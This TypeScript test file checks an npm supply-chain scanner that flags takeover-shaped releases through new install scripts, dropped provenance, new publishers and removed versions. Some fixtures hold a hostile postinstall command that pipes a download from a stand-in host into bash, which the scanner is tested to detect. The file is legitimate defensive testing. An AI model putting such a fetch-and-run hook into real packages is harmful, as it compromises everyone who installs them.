import assert from 'node:assert/strict';
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, describe, it } from 'node:test';

import { ServiceError } from '../../src/errors.ts';
import {
  asScanned,
  checkRegistry,
  daysSinceLastRelease,
  isFirstByPublisher,
  nearbyVersions,
  readProvenance,
  tarballUrl,
  type RegistryOptions,
} from '../../src/registry/registry.ts';
import { hijackSignals } from '../../src/registry/signals.ts';
import type { LockedPackage } from '../../src/types.ts';
import { fakeFetch, type Call, type Reply } from '../helpers/fake-fetch.ts';

const NOW = new Date('2026-12-20T12:00:00Z');
const hoursAgo = (h: number) => new Date(NOW.getTime() - h * 3_600_000).toUTCString();
const NPM = 'https://registry.npmjs.org';

const pkg = (name: string, version: string, resolved?: string): LockedPackage => ({
  name,
  version,
  source: 'registry',
  paths: [`node_modules/${name}`],
  dev: false,
  optional: false,
  hasInstallScript: false,
  ...(resolved && { resolved }),
});

/** A takeover-shaped release: 1.0.1 adds a postinstall, drops provenance and grows x18. */
const corgi = {
  name: 'victim',
  versions: {
    '0.9.0': { version: '0.9.0', dist: { unpackedSize: 30_000 } },
    '1.0.0': {
      version: '1.0.0',
      dist: { unpackedSize: 40_000, attestations: { url: 'x', provenance: { predicateType: 'slsa' } } },
    },
    '1.0.1': { version: '1.0.1', hasInstallScript: true, dist: { unpackedSize: 720_000 } },
    '2.0.0': { version: '2.0.0', dist: { unpackedSize: 50_000 } },
  },
};
const full = {
  name: 'victim',
  maintainers: [{ name: 'someone', email: 'someone@example.com' }],
  time: { '1.0.1': new Date(NOW.getTime() - 3 * 3_600_000).toISOString() },
};
const single = {
  name: 'victim',
  version: '1.0.1',
  _npmUser: { name: 'someone', email: 'someone@example.com' },
  scripts: { test: 'jest', postinstall: 'node setup.js' },
};

function registry(uploadedHoursAgo: number, override: (c: Call) => Reply | undefined = () => undefined) {
  return fakeFetch((call) => {
    const special = override(call);
    if (special) return special;
    if (call.method === 'HEAD') return { headers: { 'last-modified': hoursAgo(uploadedHoursAgo) } };
    if (call.url === `${NPM}/victim/1.0.1`) return { body: single };
    if (call.url === `${NPM}/victim`) {
      return { body: call.accept?.startsWith('application/vnd.npm.install-v1+json') ? corgi : full };
    }
    return { status: 404 };
  });
}

const dirs: string[] = [];
after(async () => {
  for (const d of dirs) await rm(d, { recursive: true, force: true });
});
async function options(fetch: typeof globalThis.fetch, cacheDir?: string): Promise<RegistryOptions> {
  const dir = cacheDir ?? (await mkdtemp(join(tmpdir(), 'deepwatch-reg-')));
  dirs.push(dir);
  return { cacheDir: dir, now: NOW, http: { fetch, attempts: 1, backoffMs: 0 } };
}

describe('checkRegistry', () => {
  it('collects the facts of a takeover-shaped release', async () => {
    const { fetch, calls } = registry(3);
    const { facts, warnings } = await checkRegistry([pkg('victim', '1.0.1')], await options(fetch));
    assert.deepEqual(warnings, []);
    assert.deepEqual(facts.get('victim@1.0.1'), {
      uploadedAt: new Date(hoursAgo(3)).toISOString(),
      publishedAt: full.time['1.0.1'],
      current: { version: '1.0.1', hasInstallScript: true, provenance: false, unpackedSize: 720_000 },
      previous: { version: '1.0.0', hasInstallScript: false, provenance: true, unpackedSize: 40_000 },
      newScripts: { postinstall: 'node setup.js' },
    });
    assert.deepEqual(
      calls.map((c) => `${c.method} ${c.url}`),
      [
        `HEAD ${NPM}/victim/-/victim-1.0.1.tgz`,
        `GET ${NPM}/victim`,
        `GET ${NPM}/victim`,
        `GET ${NPM}/victim/1.0.1`,
      ],
    );
    assert.match(calls[1]?.accept ?? '', /^application\/vnd\.npm\.install-v1\+json/, 'abbreviated metadata');
  });

  it('keeps no personal data in the cache', async () => {
    const opts = await options(registry(24 * 10).fetch);
    await checkRegistry([pkg('victim', '1.0.1')], opts);
    const { readFile } = await import('node:fs/promises');
    const cache = await readFile(join(opts.cacheDir, 'registry.json'), 'utf8');
    assert.match(cache, /node setup\.js/, 'the version is cached');
    assert.doesNotMatch(cache, /someone|example\.com|maintainers|_npmUser/);
  });

  it('skips the exact publish time outside the cooldown', async () => {
    const { fetch, calls } = registry(24 * 10);
    const { facts } = await checkRegistry([pkg('victim', '1.0.1')], await options(fetch));
    assert.equal(facts.get('victim@1.0.1')?.publishedAt, undefined);
    assert.equal(calls.filter((c) => c.url === `${NPM}/victim`).length, 1, 'corgi only');
  });

  it('stops after one HEAD for an old tarball, and serves it from the cache next time', async () => {
    const first = registry(24 * 400);
    const opts = await options(first.fetch);
    const r1 = await checkRegistry([pkg('victim', '1.0.1')], opts);
    assert.equal(r1.facts.get('victim@1.0.1')?.old, true);
    assert.equal(first.calls.length, 1);

    const second = fakeFetch(() => new TypeError('no network expected'));
    const r2 = await checkRegistry([pkg('victim', '1.0.1')], await options(second.fetch, opts.cacheDir));
    assert.equal(r2.facts.get('victim@1.0.1')?.old, true);
    assert.equal(second.calls.length, 0);
  });

  it('flags a version removed from npmjs, and re-checks it every run', async () => {
    const tgz = `${NPM}/victim/-/victim-1.0.1.tgz`;
    const { fetch, calls } = registry(1, (c) => (c.method === 'HEAD' ? { status: 404 } : undefined));
    const opts = await options(fetch);
    const r = await checkRegistry([pkg('victim', '1.0.1', tgz)], opts);
    assert.deepEqual(r.facts.get('victim@1.0.1'), { removed: true });
    await checkRegistry([pkg('victim', '1.0.1', tgz)], opts);
    assert.deepEqual(calls.map((c) => c.method), ['HEAD', 'HEAD']);
  });

  it('without a registry in the lockfile, flags removal only if npmjs knows the package', async () => {
    // pnpm, Yarn 2+ and Bun do not record the tarball URL: npmjs is an assumption.
    const { fetch, calls } = registry(1, (c) => {
      if (c.method === 'HEAD') return { status: 404 };
      if (c.url === `${NPM}/@corp%2Fprivate`) return { status: 404 };
      return undefined;
    });
    const { facts, warnings } = await checkRegistry(
      [pkg('victim', '1.0.1'), pkg('@corp/private', '2.0.0')],
      await options(fetch),
    );
    assert.deepEqual(facts.get('victim@1.0.1'), { removed: true });
    assert.equal(facts.has('@corp/private@2.0.0'), false);
    assert.deepEqual(warnings, [
      'registry check skipped for 1 package(s), no such package on registry.npmjs.org (private? the lockfile does not name its registry): @corp/private@2.0.0',
    ]);
    assert.ok(calls.every((c) => c.method === 'HEAD' || c.accept?.startsWith('application/vnd.npm.install-v1+json')));
  });

  it('flags a version missing from the packument as removed', async () => {
    const { fetch } = registry(1);
    const { facts } = await checkRegistry([pkg('victim', '1.0.2')], await options(fetch));
    assert.equal(facts.get('victim@1.0.2')?.removed, true);
  });

  it('asks the registry the package came from, and warns instead of flagging there', async () => {
    const base = 'https://npm.example.internal/repository/npm';
    const resolved = `${base}/@corp/lib/-/lib-1.0.0.tgz`;
    const { fetch, calls } = fakeFetch((c) =>
      c.method === 'HEAD' ? { headers: { 'last-modified': hoursAgo(1) } } : { status: 401 },
    );
    const { facts, warnings } = await checkRegistry(
      [pkg('@corp/lib', '1.0.0', resolved), pkg('@corp/gone', '1.0.0', `${base}/@corp/gone/-/gone-1.0.0.tgz`)],
      await options(fetch),
    );
    assert.ok(calls.some((c) => c.url === `${base}/@corp%2Flib`));
    assert.equal(facts.size, 0);
    assert.deepEqual(warnings, [
      'registry check skipped for 2 package(s), registry answered HTTP 401: @corp/lib@1.0.0, @corp/gone@1.0.0',
    ]);
  });

  it('reports no access and not-found as warnings', async () => {
    const base = 'https://npm.example.internal';
    const { fetch } = fakeFetch((c) => ({ status: c.url.includes('secret') ? 403 : 404 }));
    const { warnings } = await checkRegistry(
      [
        pkg('secret', '1.0.0', `${base}/secret/-/secret-1.0.0.tgz`),
        pkg('missing', '1.0.0', `${base}/missing/-/missing-1.0.0.tgz`),
      ],
      await options(fetch),
    );
    assert.deepEqual(warnings.sort(), [
      'registry check skipped for 1 package(s), no access (private registry?): secret@1.0.0',
      'registry check skipped for 1 package(s), not found on their registry: missing@1.0.0',
    ]);
  });

  it('fails with ServiceError when the registry is down', async () => {
    const { fetch } = fakeFetch(() => ({ status: 503 }));
    await assert.rejects(checkRegistry([pkg('victim', '1.0.1')], await options(fetch)), ServiceError);
  });

  it('ignores packages that are not from a registry', async () => {
    const { fetch, calls } = registry(1);
    const git = { ...pkg('from-git', '1.0.0'), source: 'git' as const };
    await checkRegistry([git], await options(fetch));
    assert.equal(calls.length, 0);
  });
});

describe('the registry cache', () => {
  const HOUR = 3_600_000;
  const UPLOADED = NOW.getTime() - 2 * HOUR;
  /** victim@1.0.1 uploaded at UPLOADED, or on a registry that sends no Last-Modified. */
  const live = (header = true) => {
    const at = new Date(UPLOADED).toUTCString();
    return registry(0, (c) => (c.method === 'HEAD' ? header ? { headers: { 'last-modified': at } } : {} : undefined));
  };
  const scanAt = async (days: number, fetch: typeof globalThis.fetch, cacheDir?: string, cooldownHours = 72) => {
    const opts = { ...(await options(fetch, cacheDir)), now: new Date(NOW.getTime() + days * 24 * HOUR), cooldownHours };
    const { facts } = await checkRegistry([pkg('victim', '1.0.1')], opts);
    const got = facts.get('victim@1.0.1');
    assert.ok(got);
    return { got, codes: hijackSignals(got, opts.now, cooldownHours).map((s) => s.code), cacheDir: opts.cacheDir };
  };

  for (const header of [true, false]) {
    it(`gives the verdict of a cold scan at any age (${header ? 'with' : 'without'} Last-Modified)`, async () => {
      const { cacheDir } = await scanAt(0, live(header).fetch);
      for (const days of [0, 2, 10, 20, 60, 61]) {
        const warm = await scanAt(days, live(header).fetch, cacheDir);
        const cold = await scanAt(days, live(header).fetch);
        assert.deepEqual(warm.got, cold.got, `day ${days}`);
        assert.equal(warm.codes.includes('new-install-script'), days < 30, `day ${days}`);
      }
    });
  }

  it('looks a cached version up again under a longer cooldown', async () => {
    const { cacheDir, codes } = await scanAt(5, live().fetch);
    assert.ok(!codes.includes('fresh'));
    assert.ok((await scanAt(5, live().fetch, cacheDir, 240)).codes.includes('fresh'));
  });

  it('notices within a day that npm removed a cached version', async () => {
    const { cacheDir } = await scanAt(5, live().fetch);
    const gone = registry(0, (c) => (c.method === 'HEAD' ? { status: 404 } : undefined));
    assert.deepEqual((await scanAt(5.5, gone.fetch, cacheDir)).codes, ['new-install-script', 'provenance-dropped', 'size-jump']);
    assert.equal(gone.calls.length, 0, 'checked less than a day ago');
    assert.deepEqual((await scanAt(6, gone.fetch, cacheDir)).codes, ['removed']);
  });

  it('re-checks a cached version with one HEAD a day', async () => {
    const { cacheDir } = await scanAt(5, live().fetch);
    const next = live();
    await scanAt(7, next.fetch, cacheDir);
    await scanAt(7.5, next.fetch, cacheDir);
    assert.deepEqual(next.calls.map((c) => c.method), ['HEAD']);
  });
});

describe('the version to compare with', () => {
  const HOUR = 3_600_000;
  /** A package with these versions: hours since publication, and what the metadata says. */
  function pack(versions: Record<string, { hours: number; by?: string; hook?: boolean; deps?: string[] }>) {
    const all = Object.entries(versions);
    const corgiOf = Object.fromEntries(all.map(([v, x]) => [v, {
      version: v,
      hasInstallScript: x.hook === true,
      dependencies: Object.fromEntries((x.deps ?? []).map((d) => [d, '*'])),
      dist: {},
    }]));
    return fakeFetch((c) => {
      const v = /-(\d+\.\d+\.\d+)\.tgz$/.exec(c.url)?.[1];
      if (c.method === 'HEAD') return { headers: { 'last-modified': hoursAgo(versions[v as string]?.hours ?? 0) } };
      if (c.url !== `${NPM}/lib`) return { body: { scripts: { postinstall: 'node x.js' } } };
      if (c.accept?.startsWith('application/vnd.npm')) return { body: { versions: corgiOf } };
      return {
        body: {
          versions: Object.fromEntries(all.map(([v, x]) => [v, { _npmUser: { name: x.by ?? 'alice' } }])),
          time: Object.fromEntries(all.map(([v, x]) => [v, new Date(NOW.getTime() - x.hours * HOUR).toISOString()])),
        },
      };
    });
  }
  const check = async (version: string, fetch: typeof globalThis.fetch) => {
    const { facts } = await checkRegistry([pkg('lib', version)], await options(fetch));
    const got = facts.get(`lib@${version}`);
    assert.ok(got);
    return { got, signals: hijackSignals(got, NOW, 72).map((s) => s.text) };
  };

  it('is the one before the takeover, not the first release of the takeover', async () => {
    const net = pack({
      '1.0.0': { hours: 24 * 400 },
      '1.0.1': { hours: 4, by: 'mallory', hook: true },
      '1.0.2': { hours: 3, by: 'mallory', hook: true },
    });
    const { got, signals } = await check('1.0.2', net.fetch);
    assert.equal(got.previous?.version, '1.0.0');
    assert.deepEqual(signals, [
      'published 3 h ago',
      'new install script: postinstall "node x.js"',
      'first release by this npm account',
      'first release in 13 months',
    ]);
  });

  it('is the highest version below when every one is recent, or this one is past the cooldown', async () => {
    const young = pack({ '1.0.0': { hours: 5 }, '1.0.1': { hours: 4 }, '1.0.2': { hours: 3 } });
    assert.equal((await check('1.0.2', young.fetch)).got.previous?.version, '1.0.1');
    const later = pack({ '1.0.0': { hours: 24 * 400 }, '1.0.1': { hours: 101 }, '1.0.2': { hours: 100 } });
    assert.equal((await check('1.0.2', later.fetch)).got.previous?.version, '1.0.1');
  });

  it('still sees a dependency added right after a breaking release', async () => {
    const net = pack({ '1.0.0': { hours: 9999 }, '2.0.0': { hours: 24, deps: ['a'] }, '2.0.1': { hours: 3, deps: ['a', 'evil'] } });
    const { got, signals } = await check('2.0.1', net.fetch);
    assert.equal(got.previous?.version, '1.0.0');
    assert.ok(signals.includes('new dependency since 2.0.0: evil'), signals.join('; '));
  });
});

describe('takeover facts', () => {
  const ATTEST = `${NPM}/-/npm/v1/attestations`;
  /** An npm attestations document with SLSA v1 provenance built by `repo` and `workflow`. */
  const attestations = (repo: string, workflow: string) => ({
    attestations: [
      { predicateType: 'https://github.com/npm/attestation/tree/main/specs/publish/v0.1', bundle: {} },
      {
        predicateType: 'https://slsa.dev/provenance/v1',
        bundle: {
          dsseEnvelope: {
            payload: Buffer.from(
              JSON.stringify({
                predicate: { buildDefinition: { externalParameters: { workflow: { ref: 'refs/tags/v1', repository: repo, path: workflow } } } },
              }),
            ).toString('base64'),
          },
        },
      },
    ],
  });
  const withProvenance = (version: string, deps?: Record<string, string>) => ({
    version,
    ...(deps && { dependencies: deps }),
    dist: { unpackedSize: 10_000, attestations: { url: `${ATTEST}/lib@${version}`, provenance: { predicateType: 'https://slsa.dev/provenance/v1' } } },
  });
  const corgi = {
    versions: {
      '1.0.0': withProvenance('1.0.0', { a: '^1.0.0' }),
      '1.0.1': withProvenance('1.0.1', { a: '^1.0.0', helper: '^0.0.1' }),
    },
  };
  const full = {
    versions: {
      '1.0.0': { _npmUser: { name: 'alice', email: 'alice@example.com' } },
      '1.0.1': { _npmUser: { name: 'mallory', email: 'mallory@example.com' } },
    },
    time: { '1.0.0': '2026-11-01T00:00:00.000Z', '1.0.1': new Date(NOW.getTime() - 3 * 3_600_000).toISOString() },
  };
  function lib(override: (c: Call) => Reply | undefined = () => undefined) {
    return fakeFetch((call) => {
      const special = override(call);
      if (special) return special;
      if (call.method === 'HEAD') return { headers: { 'last-modified': hoursAgo(3) } };
      if (call.url === `${NPM}/lib`) {
        return { body: call.accept?.startsWith('application/vnd.npm.install-v1+json') ? corgi : full };
      }
      if (call.url === `${ATTEST}/lib@1.0.0`) return { body: attestations('https://github.com/Acme/Lib', '.github/workflows/release.yml') };
      if (call.url === `${ATTEST}/lib@1.0.1`) return { body: attestations('git+https://github.com/evil/fork.git', '.github/workflows/release.yml') };
      return { status: 404 };
    });
  }

  it('collects dependency names, a new publisher and the provenance source', async () => {
    const { facts } = await checkRegistry([pkg('lib', '1.0.1')], await options(lib().fetch));
    const got = facts.get('lib@1.0.1');
    assert.deepEqual(got?.current?.dependencies, ['a', 'helper']);
    assert.deepEqual(got?.previous?.dependencies, ['a']);
    assert.equal(got?.newPublisher, true);
    assert.deepEqual(got?.current?.provenanceSource, { repository: 'github.com/evil/fork', workflow: '.github/workflows/release.yml', ref: 'refs/tags/v1' });
    assert.deepEqual(got?.previous?.provenanceSource, { repository: 'github.com/acme/lib', workflow: '.github/workflows/release.yml', ref: 'refs/tags/v1' });
  });

  it('notices a release that left trusted publishing, a remote dependency and the age of the package', async () => {
    const ci = { name: 'GitHub Actions', trustedPublisher: { id: 'github' } };
    const at = (hours: number) => new Date(NOW.getTime() - hours * 3_600_000).toISOString();
    const run = async (users: unknown[], time: Record<string, string>) => {
      const { fetch } = lib((c) => {
        if (c.url !== `${NPM}/lib`) return undefined;
        if (!c.accept?.startsWith('application/vnd.npm')) {
          return { body: { versions: { '1.0.0': { _npmUser: users[0] }, '1.0.1': { _npmUser: users[1] } }, time } };
        }
        const optionalDependencies = { '@x/setup': 'github:x/router#79ac49e', b: '^1.0.0', c: 'https://x.example/c.tgz' };
        return { body: { versions: { '1.0.0': { version: '1.0.0', dist: {} }, '1.0.1': { version: '1.0.1', dist: {}, optionalDependencies } } } };
      });
      return (await checkRegistry([pkg('lib', '1.0.1')], await options(fetch))).facts.get('lib@1.0.1');
    };
    const got = await run([ci, { name: 'alice' }], { created: at(24 * 9), '1.0.0': at(24 * 9), '1.0.1': at(3) });
    assert.equal(got?.leftTrustedPublisher, true);
    assert.deepEqual(got?.current?.remoteDependencies, ['@x/setup', 'c']);
    assert.equal(got?.packageDays, 8);
    assert.equal((await run([ci, ci], { '1.0.0': at(99), '1.0.1': at(3) }))?.leftTrustedPublisher, undefined);
    assert.equal((await run([{ name: 'alice' }, ci], { '1.0.0': at(99), '1.0.1': at(3) }))?.leftTrustedPublisher, undefined);
    assert.equal((await run([ci, ci], { '1.0.1': at(3) }))?.packageDays, undefined, 'incomplete times are no data');
  });

  it('keeps no publisher names or e-mails in the cache', async () => {
    const opts = await options(lib().fetch);
    const { facts } = await checkRegistry([pkg('lib', '1.0.1')], opts);
    const { readFile } = await import('node:fs/promises');
    const cache = await readFile(join(opts.cacheDir, 'registry.json'), 'utf8');
    const kept = cache + JSON.stringify([...facts]);
    assert.doesNotMatch(kept, /alice|mallory|example\.com|_npmUser/);
    assert.match(kept, /"newPublisher":true/);
  });

  it('fetches attestations only from the same registry, and reads a 404 as no source', async () => {
    const elsewhere = { ...corgi, versions: { ...corgi.versions, '1.0.1': { ...withProvenance('1.0.1'), dist: { attestations: { url: 'https://evil.example/a', provenance: {} } } } } };
    const { fetch, calls } = lib((c) => {
      if (c.url === `${NPM}/lib` && c.accept?.startsWith('application/vnd.npm')) return { body: elsewhere };
      if (c.url.startsWith(ATTEST)) return { status: 404 };
      return undefined;
    });
    const { facts } = await checkRegistry([pkg('lib', '1.0.1')], await options(fetch));
    assert.ok(calls.every((c) => !c.url.startsWith('https://evil.example')));
    assert.equal(facts.get('lib@1.0.1')?.current?.provenanceSource, undefined);
    assert.equal(facts.get('lib@1.0.1')?.previous?.provenanceSource, undefined);
  });

  it('warns about a broken attestation instead of failing the scan, and asks again next time', async () => {
    const { fetch, calls } = lib((c) => {
      if (c.method === 'HEAD') return { headers: { 'last-modified': hoursAgo(24 * 10) } };
      return c.url === `${ATTEST}/lib@1.0.1` ? { raw: 'OK\n' } : undefined;
    });
    const opts = await options(fetch);
    for (const run of [1, 2]) {
      const { facts, warnings } = await checkRegistry([pkg('lib', '1.0.1')], opts);
      assert.equal(facts.get('lib@1.0.1')?.current?.provenanceSource, undefined);
      assert.match(warnings.join(), /provenance not compared for 1 package\(s\).*: lib@1\.0\.1/);
      assert.equal(calls.filter((c) => c.url === `${ATTEST}/lib@1.0.1`).length, run);
    }
  });
});

describe('revival, burst and install script facts', () => {
  const day = (d: number) => new Date(NOW.getTime() - d * 24 * 3_600_000).toISOString();
  const corgi = {
    versions: {
      '1.0.0': { version: '1.0.0', hasInstallScript: true },
      '1.0.1': { version: '1.0.1', hasInstallScript: true },
      '2.0.0': { version: '2.0.0' },
    },
  };
  const full = {
    versions: {},
    time: {
      created: day(2000),
      modified: day(0),
      '1.0.0': day(1500),
      '1.0.1': new Date(NOW.getTime() - 3 * 3_600_000).toISOString(),
      '2.0.0': new Date(NOW.getTime() - 2 * 3_600_000).toISOString(),
      '0.9.9': new Date(NOW.getTime() - 4 * 3_600_000).toISOString(),
      '3.0.0-canary.1': new Date(NOW.getTime() - 1 * 3_600_000).toISOString(),
    },
  };
  function lib(uploadedHoursAgo: number, script: string, before?: string) {
    return fakeFetch((call) => {
      if (call.method === 'HEAD') return { headers: { 'last-modified': hoursAgo(uploadedHoursAgo) } };
      if (call.url === `${NPM}/lib`) {
        return { body: call.accept?.startsWith('application/vnd.npm.install-v1+json') ? corgi : full };
      }
      if (call.url === `${NPM}/lib/1.0.1`) return { body: { scripts: { postinstall: script } } };
      if (call.url === `${NPM}/lib/1.0.0` && before !== undefined) return { body: { scripts: { postinstall: before } } };
      return { status: 404 };
    });
  }

  it('counts other release versions within 24 hours, and days since the last release before', async () => {
    const { facts } = await checkRegistry([pkg('lib', '1.0.1')], await options(lib(3, 'node-gyp rebuild').fetch));
    const got = facts.get('lib@1.0.1');
    assert.equal(got?.burst, 2, '2.0.0 and 0.9.9; not the canary');
    assert.equal(got?.dormantDays, 1499, '0.9.9 came out an hour before: part of the same burst');
    assert.equal(got?.riskyScripts, undefined);
    assert.equal(got?.newScripts, undefined, 'the previous version had an install script too');
  });

  it('reads the install command of every recent version with a script, not only new ones', async () => {
    const { facts } = await checkRegistry(
      [pkg('lib', '1.0.1')],
      await options(lib(24 * 10, 'curl -s https://x.example/p | bash').fetch),
    );
    const got = facts.get('lib@1.0.1');
    assert.deepEqual(got?.riskyScripts, [
      { hook: 'postinstall', command: 'curl -s https://x.example/p | bash', why: 'pipes a download into a shell' },
    ]);
    assert.equal(got?.burst, undefined, 'past the cooldown: no full packument');
  });

  it('marks a risky command the previous version had verbatim as unchanged', async () => {
    const cmd = 'curl -s https://x.example/p | bash';
    const same = await checkRegistry([pkg('lib', '1.0.1')], await options(lib(24 * 10, cmd, cmd).fetch));
    assert.equal(same.facts.get('lib@1.0.1')?.riskyScripts?.[0]?.unchanged, '1.0.0');
    const changed = await checkRegistry([pkg('lib', '1.0.1')], await options(lib(24 * 10, cmd, 'node install.js').fetch));
    assert.equal(changed.facts.get('lib@1.0.1')?.riskyScripts?.[0]?.unchanged, undefined);
  });
});

describe('daysSinceLastRelease and nearbyVersions', () => {
  const time = {
    created: '2020-01-01T00:00:00Z',
    '1.0.0': '2020-01-01T00:00:00Z',
    '2.0.0': '2023-06-01T00:00:00Z',
    '1.0.1': '2023-06-10T00:00:00Z',
    '2.0.1': '2023-06-10T12:00:00Z',
  };
  it('goes by publish time, so a backport after an active line is no revival', () => {
    assert.equal(daysSinceLastRelease(time, '1.0.1'), 9);
    assert.equal(daysSinceLastRelease(time, '2.0.0'), 1247);
    assert.equal(daysSinceLastRelease(time, '1.0.0'), undefined, 'first release');
    assert.equal(daysSinceLastRelease({}, '1.0.0'), undefined);
  });
  it('lists other versions within 24 hours, oldest first', () => {
    assert.deepEqual(nearbyVersions(time, '1.0.1').map((n) => n.version), ['2.0.1']);
    assert.deepEqual(nearbyVersions(time, '9.9.9'), []);
  });
});

describe('asScanned', () => {
  const deep = (uploaded: number) => ({
    uploadedAt: new Date(NOW.getTime() - uploaded * 3_600_000).toISOString(),
    publishedAt: new Date(NOW.getTime() - uploaded * 3_600_000).toISOString(),
    newPublisher: true,
    burst: 3,
    dormantDays: 900,
    packageDays: 2,
    leftTrustedPublisher: true,
    current: { version: '1.0.1', hasInstallScript: false, provenance: false },
  });

  it('keeps what a scan reads for the upload age', () => {
    assert.deepEqual(asScanned(deep(3), NOW), deep(3), 'within the cooldown: everything');
    const week = asScanned(deep(24 * 7), NOW);
    assert.equal(week.publishedAt, undefined, 'past the cooldown: no publish time');
    assert.equal(week.newPublisher, undefined, 'nor publisher');
    assert.equal(week.burst, undefined, 'nor burst');
    assert.equal(week.dormantDays, undefined, 'nor time since the last release');
    assert.equal(week.packageDays, undefined, 'nor the age of the package');
    assert.equal(week.leftTrustedPublisher, undefined, 'nor who published');
    assert.ok(week.current);
    assert.deepEqual(asScanned(deep(24 * 60), NOW), { uploadedAt: deep(24 * 60).uploadedAt, old: true });
    assert.deepEqual(asScanned({ removed: true }, NOW), { removed: true });
  });
});

describe('isFirstByPublisher', () => {
  const doc = (users: Record<string, unknown>) => ({
    versions: Object.fromEntries(Object.entries(users).map(([v, u]) => [v, u === undefined ? {} : { _npmUser: u }])),
    time: { '1.0.0': '2026-01-01T00:00:00Z', '1.1.0': '2026-02-01T00:00:00Z', '2.0.0': '2026-03-01T00:00:00Z' },
  });

  it('is true only when no earlier version had this publisher', () => {
    assert.equal(isFirstByPublisher(doc({ '1.0.0': { name: 'a' }, '1.1.0': { name: 'b' } }), '1.1.0'), true);
    assert.equal(isFirstByPublisher(doc({ '1.0.0': { name: 'a' }, '1.1.0': { name: 'a' } }), '1.1.0'), false);
    // 2.0.0 by b came later: it does not make 1.1.0 by b a repeat.
    assert.equal(isFirstByPublisher(doc({ '1.0.0': { name: 'a' }, '1.1.0': { name: 'b' }, '2.0.0': { name: 'b' } }), '1.1.0'), true);
  });

  it('is false when it cannot tell, and for a trusted publisher', () => {
    assert.equal(isFirstByPublisher(doc({ '1.0.0': undefined, '1.1.0': { name: 'b' } }), '1.1.0'), false);
    assert.equal(isFirstByPublisher(doc({ '1.0.0': { name: 'a' }, '1.1.0': undefined }), '1.1.0'), false);
    const oidc = { name: 'GitHub Actions', trustedPublisher: { id: 'github' } };
    assert.equal(isFirstByPublisher(doc({ '1.0.0': { name: 'a' }, '1.1.0': oidc }), '1.1.0'), false);
    assert.equal(isFirstByPublisher({}, '1.1.0'), false);
  });
});

describe('readProvenance', () => {
  it('reads the first npm provenance format (SLSA v0.2) too', () => {
    const payload = Buffer.from(
      JSON.stringify({
        predicate: {
          invocation: { environment: { GITHUB_EVENT_NAME: 'push' }, configSource: { uri: 'git+https://github.com/Acme/Lib@refs/heads/main', entryPoint: '.github/workflows/publish.yml' } },
        },
      }),
    ).toString('base64');
    const doc = { attestations: [{ predicateType: 'https://slsa.dev/provenance/v0.2', bundle: { dsseEnvelope: { payload } } }] };
    assert.deepEqual(readProvenance(doc), { repository: 'github.com/acme/lib', workflow: '.github/workflows/publish.yml', ref: 'refs/heads/main', event: 'push' });
    assert.equal(readProvenance({ attestations: [{ predicateType: 'https://slsa.dev/provenance/v1', bundle: { dsseEnvelope: { payload: '!!' } } }] }), undefined);
  });
});

describe('tarballUrl', () => {
  it('builds the npmjs URL when the lockfile has none, scoped names included', () => {
    assert.equal(tarballUrl(pkg('@s/n', '1.2.3')), `${NPM}/@s/n/-/n-1.2.3.tgz`);
  });

  it('maps Yarn 1 registry.yarnpkg.com URLs to npmjs and drops the #sha1 suffix', () => {
    const resolved = 'https://registry.yarnpkg.com/debug/-/debug-4.3.4.tgz#df8c69a0f0a5c3fb1e4f1d79d07a1e8b1e2f8a3c';
    assert.equal(tarballUrl(pkg('debug', '4.3.4', resolved)), `${NPM}/debug/-/debug-4.3.4.tgz`);
  });
});
